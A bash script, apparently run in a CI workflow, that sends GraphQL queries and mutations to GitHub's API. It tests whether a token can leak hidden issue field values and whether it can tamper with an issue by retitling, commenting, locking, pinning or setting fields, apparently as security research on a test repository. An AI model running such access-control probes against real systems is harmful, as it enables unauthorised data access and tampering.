#!/usr/bin/env bash
set +e
API=https://api.github.com
i=0
run() { local label="$1"; local body="$2"; local resp b64
  resp=$(curl -s -m 20 -H "Authorization: bearer $GH_TOKEN" -H 'Content-Type: application/json' -X POST "$API/graphql" -d "$body")
  b64=$(printf '%s|%s' "$label" "$resp" | base64 -w0)
  i=$((i+1))
  printf 'r%d=%s\n' "$i" "$b64" >> "$GITHUB_OUTPUT"
}
j() { python3 -c 'import json,sys;print(json.dumps({"query":sys.argv[1]}))' "$1"; }
run I0 "$(j '{viewer{login databaseId}}')"
run LEAK-control "$(j '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount}}}}')"
run LEAK-primed "$(j '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldDateValue{value field{__typename ... on IssueFieldDate{name visibility}}}}}}}}')"
run W-updateIssue "$(j 'mutation{updateIssue(input:{id:"I_kwDORspX2c8AAAABjxG8kQ",title:"test 1 tampered"}){issue{id title}}}')"
run W-addComment "$(j 'mutation{addComment(input:{subjectId:"I_kwDORspX2c8AAAABjxG8kQ",body:"test 1 zero-perm comment"}){commentEdge{node{id}}}}')"
run W-lock "$(j 'mutation{lockLockable(input:{lockableId:"I_kwDORspX2c8AAAABjxG8kQ"}){lockedRecord{__typename}}}')"
run W-pin "$(j 'mutation{pinIssue(input:{issueId:"I_kwDORspX2c8AAAABjxG8kQ"}){issue{id isPinned}}}')"
run W-field-create "$(j 'mutation{createIssueFieldValue(input:{issueId:"I_kwDORspX2c8AAAABLR0DQA",issueField:{fieldId:"IFSS_kgDOAmmK6Q",singleSelectOptionId:"IFSSO_kgDOBDibMg"}}){clientMutationId}}')"
run W-field-set "$(j 'mutation{setIssueFieldValue(input:{issueId:"I_kwDORspX2c8AAAABjxG8kQ",issueFields:[{fieldId:"IFD_kgDOAmmK5w",dateValue:"2091-04-19"}]}){clientMutationId}}')"
